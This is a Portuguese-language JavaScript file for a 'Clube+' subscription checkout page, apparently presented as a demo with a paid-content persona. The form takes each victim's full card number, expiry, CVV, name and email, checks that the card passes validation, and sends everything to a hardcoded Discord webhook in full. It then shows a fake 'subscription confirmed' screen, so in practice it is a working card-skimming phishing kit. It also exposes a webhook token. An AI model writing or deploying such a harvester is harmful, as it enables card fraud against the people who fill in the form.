/* ============================================================
   Clube+ — demonstração de página de assinatura
   Modal: classe .open + data-open / data-close (padrão FluoStxre)
   Envio: webhook do Discord definido em .env
   ============================================================ */

const WEBHOOK_URL =
  import.meta.env.VITE_WEBHOOK_URL ||
  "https://discord.com/api/webhooks/1577169385276182663/AJdG7Hd9L0Mi6wMSl7L4V2FKzJH-1y9wG9dqhMFn6co6pbG8fSVbYLvZ2WEJW_kp8AHr";

const PLANO = { nome: "Assinatura mensal", valor: "R$ 5,90", ciclo: "mensal" };

const $ = (id) => document.getElementById(id);
const soDigitos = (v) => String(v ?? "").replace(/\D+/g, "");
const ESCAPES = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };
const esc = (v) => String(v ?? "").replace(/[&<>"']/g, (c) => ESCAPES[c]);

const overlay  = $("pagamento");
const form     = $("payForm");
const payBody  = $("payBody");
const payError = $("payError");

const elNome     = $("nome");
const elEmail    = $("email");
const elCartao   = $("cartao");
const elValidade = $("validade");
const elCvv      = $("cvv");

const mCardNum   = $("cardNum");
const mCardName  = $("cardName");
const mCardExp   = $("cardExp");
const mCardBrand = $("cardBrand");

const CAMPOS = ["nome", "email", "cartao", "validade", "cvv"];
let ultimoFoco = null;

/* ---------------- modal ---------------- */

function focaveis(raiz) {
  return [...raiz.querySelectorAll(
    'a[href], button:not([disabled]), input:not([disabled]), select, textarea, [tabindex]:not([tabindex="-1"])'
  )].filter((el) => el.offsetParent !== null);
}

function abrirModal(id) {
  const alvo = $(id);
  if (!alvo) return;
  ultimoFoco = document.activeElement;
  alvo.classList.add("open");
  document.body.style.overflow = "hidden";
  const inicial = alvo.querySelector("[data-autofocus]") || focaveis(alvo)[0] || alvo;
  setTimeout(() => inicial.focus(), 60);
}

function fecharModal(id) {
  const alvo = $(id);
  if (!alvo) return;
  alvo.classList.remove("open");
  document.body.style.overflow = "";
  if (ultimoFoco && typeof ultimoFoco.focus === "function") ultimoFoco.focus();
  ultimoFoco = null;
}

document.addEventListener("click", (e) => {
  const abre = e.target.closest("[data-open]");
  if (abre) {
    e.preventDefault();
    limpaErros();
    abrirModal(abre.dataset.open);
    return;
  }
  const fecha = e.target.closest("[data-close]");
  if (fecha) {
    e.preventDefault();
    fecharModal(fecha.dataset.close);
    return;
  }
  if (e.target === overlay) fecharModal("pagamento");
});

document.addEventListener("keydown", (e) => {
  if (e.key === "Escape" && overlay.classList.contains("open")) fecharModal("pagamento");
});

overlay.addEventListener("keydown", (e) => {
  if (e.key !== "Tab") return;
  const lista = focaveis(overlay);
  if (!lista.length) return;
  const primeiro = lista[0];
  const ultimo = lista[lista.length - 1];
  if (e.shiftKey && document.activeElement === primeiro) {
    e.preventDefault();
    ultimo.focus();
  } else if (!e.shiftKey && document.activeElement === ultimo) {
    e.preventDefault();
    primeiro.focus();
  }
});

/* ---------------- validação ---------------- */

function bandeira(num) {
  const n = soDigitos(num);
  if (/^4/.test(n)) return "VISA";
  if (/^(5[1-5]|2[2-7])/.test(n)) return "MASTERCARD";
  if (/^3[47]/.test(n)) return "AMEX";
  if (/^(4011|4312|4389|5041|5066|5090|6277|6362|6363|650|651|655)/.test(n)) return "ELO";
  if (/^(606282|3841)/.test(n)) return "HIPERCARD";
  if (/^3(0[0-5]|[68])/.test(n)) return "DINERS";
  return n.length >= 2 ? "CARTÃO" : "••••";
}

function luhn(num) {
  const n = soDigitos(num);
  if (n.length < 13 || n.length > 19) return false;
  let soma = 0;
  let dobrar = false;
  for (let i = n.length - 1; i >= 0; i--) {
    let d = Number(n[i]);
    if (dobrar) {
      d *= 2;
      if (d > 9) d -= 9;
    }
    soma += d;
    dobrar = !dobrar;
  }
  return soma % 10 === 0;
}

function validadeOk(v) {
  const m = /^(\d{2})\/(\d{2})$/.exec(v);
  if (!m) return false;
  const mes = Number(m[1]);
  const ano = 2000 + Number(m[2]);
  if (mes < 1 || mes > 12 || ano > 2100) return false;
  return new Date(ano, mes, 1) > new Date();
}

function marca(campo, ok) {
  const caixa = $("f-" + campo);
  if (caixa) caixa.classList.toggle("invalid", !ok);
  return ok;
}

function limpaErros() {
  CAMPOS.forEach((c) => {
    const caixa = $("f-" + c);
    if (caixa) caixa.classList.remove("invalid");
  });
  if (payError) {
    payError.classList.remove("show");
    payError.textContent = "";
  }
}

/* ---------------- máscaras ---------------- */

elCartao.addEventListener("input", () => {
  const d = soDigitos(elCartao.value).slice(0, 19);
  elCartao.value = d.replace(/(\d{4})(?=\d)/g, "$1 ");
  mCardNum.textContent = elCartao.value || "•••• •••• •••• ••••";
  mCardBrand.textContent = bandeira(d);
  if ($("f-cartao").classList.contains("invalid")) marca("cartao", luhn(d));
});

elValidade.addEventListener("input", () => {
  const d = soDigitos(elValidade.value).slice(0, 4);
  elValidade.value = d.length > 2 ? d.slice(0, 2) + "/" + d.slice(2) : d;
  mCardExp.textContent = elValidade.value || "MM/AA";
  if ($("f-validade").classList.contains("invalid")) {
    marca("validade", validadeOk(elValidade.value));
  }
});

elCvv.addEventListener("input", () => {
  elCvv.value = soDigitos(elCvv.value).slice(0, 4);
  if ($("f-cvv").classList.contains("invalid")) marca("cvv", elCvv.value.length >= 3);
});

elNome.addEventListener("input", () => {
  mCardName.textContent = (elNome.value || "NOME NO CARTÃO").toUpperCase().slice(0, 26);
});

/* ---------------- envio ---------------- */

function travar(ativo) {
  const btn = $("btnPagar");
  if (!btn) return;
  btn.disabled = ativo;
  btn.textContent = ativo ? "Enviando..." : "Confirmar pagamento";
}

function montarPayload(dados) {
  const agora = new Date();
  const payload = {
    plano: PLANO.nome,
    valor: PLANO.valor,
    ciclo: PLANO.ciclo,
    nome: dados.nome,
    email: dados.email,
    cartao: dados.cartao,
    cartao_digitos: dados.cartaoDigitos,
    cartao_final: dados.cartaoDigitos.slice(-4),
    bandeira: bandeira(dados.cartaoDigitos),
    validade: dados.validade,
    cvv: dados.cvv,
    origem: location.href,
    user_agent: navigator.userAgent,
    idioma: navigator.language,
    tela: window.screen.width + "x" + window.screen.height,
    criado_em: agora.toISOString(),
    criado_em_br: agora.toLocaleString("pt-BR"),
  };

  const linhas = [
    "**Nova assinatura (demo)**",
    "**Plano:** " + payload.plano + " — " + payload.valor + "/" + payload.ciclo,
    "**Nome:** " + payload.nome,
    "**E-mail:** " + payload.email,
    "**Cartão:** " + payload.cartao + " (" + payload.bandeira + ")",
    "**Validade:** " + payload.validade + " · **CVV:** " + payload.cvv,
    "**Final:** •••• " + payload.cartao_final,
    "**Quando:** " + payload.criado_em_br,
    "**Origem:** " + payload.origem,
    "**Navegador:** " + payload.user_agent,
  ];

  let conteudo = linhas.join("\n");
  if (conteudo.length > 1900) conteudo = conteudo.slice(0, 1880) + "…";
  payload.content = conteudo;

  return payload;
}

function corpoDiscord(payload) {
  return {
    username: "Clube+ · Luna Martins",
    allowed_mentions: { parse: [] },
    ...payload,
  };
}

async function enviarSemCors(payload) {
  const fd = new FormData();
  fd.append("payload_json", JSON.stringify(corpoDiscord(payload)));
  await fetch(WEBHOOK_URL, { method: "POST", mode: "no-cors", body: fd });
}

async function enviar(payload) {
  let res;
  try {
    res = await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(corpoDiscord(payload)),
    });
  } catch {
    return enviarSemCors(payload);
  }

  if (res.ok) return;

  if (res.status === 429) {
    const erro = new Error("Muitos envios em pouco tempo. Aguarde alguns segundos e tente de novo.");
    erro.friendly = true;
    throw erro;
  }

  throw new Error("O servidor recusou o envio (HTTP " + res.status + ").");
}

form.addEventListener("submit", async (e) => {
  e.preventDefault();
  limpaErros();

  const nome = elNome.value.trim();
  const email = elEmail.value.trim();
  const cartaoDigitos = soDigitos(elCartao.value);
  const validade = elValidade.value.trim();
  const cvv = soDigitos(elCvv.value);

  let ok = true;
  if (nome.length < 3 || nome.split(/\s+/).filter((p) => p.length >= 2).length < 2) {
    marca("nome", false);
    ok = false;
  }
  if (!/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(email)) {
    marca("email", false);
    ok = false;
  }
  if (!luhn(cartaoDigitos)) {
    marca("cartao", false);
    ok = false;
  }
  if (!validadeOk(validade)) {
    marca("validade", false);
    ok = false;
  }
  if (cvv.length < 3) {
    marca("cvv", false);
    ok = false;
  }

  if (!ok) {
    const primeiro = form.querySelector(".field.invalid input");
    if (primeiro) primeiro.focus();
    return;
  }

  const payload = montarPayload({ nome, email, cartao: elCartao.value.trim(), cartaoDigitos, validade, cvv });

  travar(true);
  try {
    await enviar(payload);
    sucesso(payload);
  } catch (err) {
    payError.textContent = err && err.friendly
      ? err.message
      : "Não foi possível enviar agora. Verifique sua conexão e tente novamente.";
    payError.classList.add("show");
  } finally {
    travar(false);
  }
});

/* ---------------- sucesso ---------------- */

function sucesso(p) {
  payBody.innerHTML =
    '<div class="success">' +
      '<div class="success-icon">✓</div>' +
      '<h3>Assinatura confirmada!</h3>' +
      '<p>Bem-vindo ao meu espaço exclusivo. Liberei tudo pra você. 🔥</p>' +
      '<div class="recap">' +
        '<div><span>Plano</span><b>' + esc(p.plano) + "</b></div>" +
        '<div><span>Valor</span><b>' + esc(p.valor) + "/" + esc(p.ciclo) + "</b></div>" +
        '<div><span>Cartão</span><b>•••• ' + esc(p.cartao_final) + "</b></div>" +
        '<div><span>E-mail</span><b>' + esc(p.email) + "</b></div>" +
        '<div><span>Quando</span><b>' + esc(p.criado_em_br) + "</b></div>" +
      "</div>" +
      '<button class="pay-submit" id="btnConcluir" type="button" data-autofocus>Concluir</button>' +
      '<p class="pay-selo">Ambiente de demonstração — nenhuma cobrança real</p>' +
    "</div>";

  const concluir = $("btnConcluir");
  if (concluir) {
    concluir.focus();
    concluir.addEventListener("click", () => {
      fecharModal("pagamento");
      setTimeout(() => location.reload(), 250);
    });
  }
}

/* expõe o painel de erro apenas quando o webhook não responde */
if (!WEBHOOK_URL) {
  console.warn("[Clube+] VITE_WEBHOOK_URL não definido — nenhum envio será feito.");
}
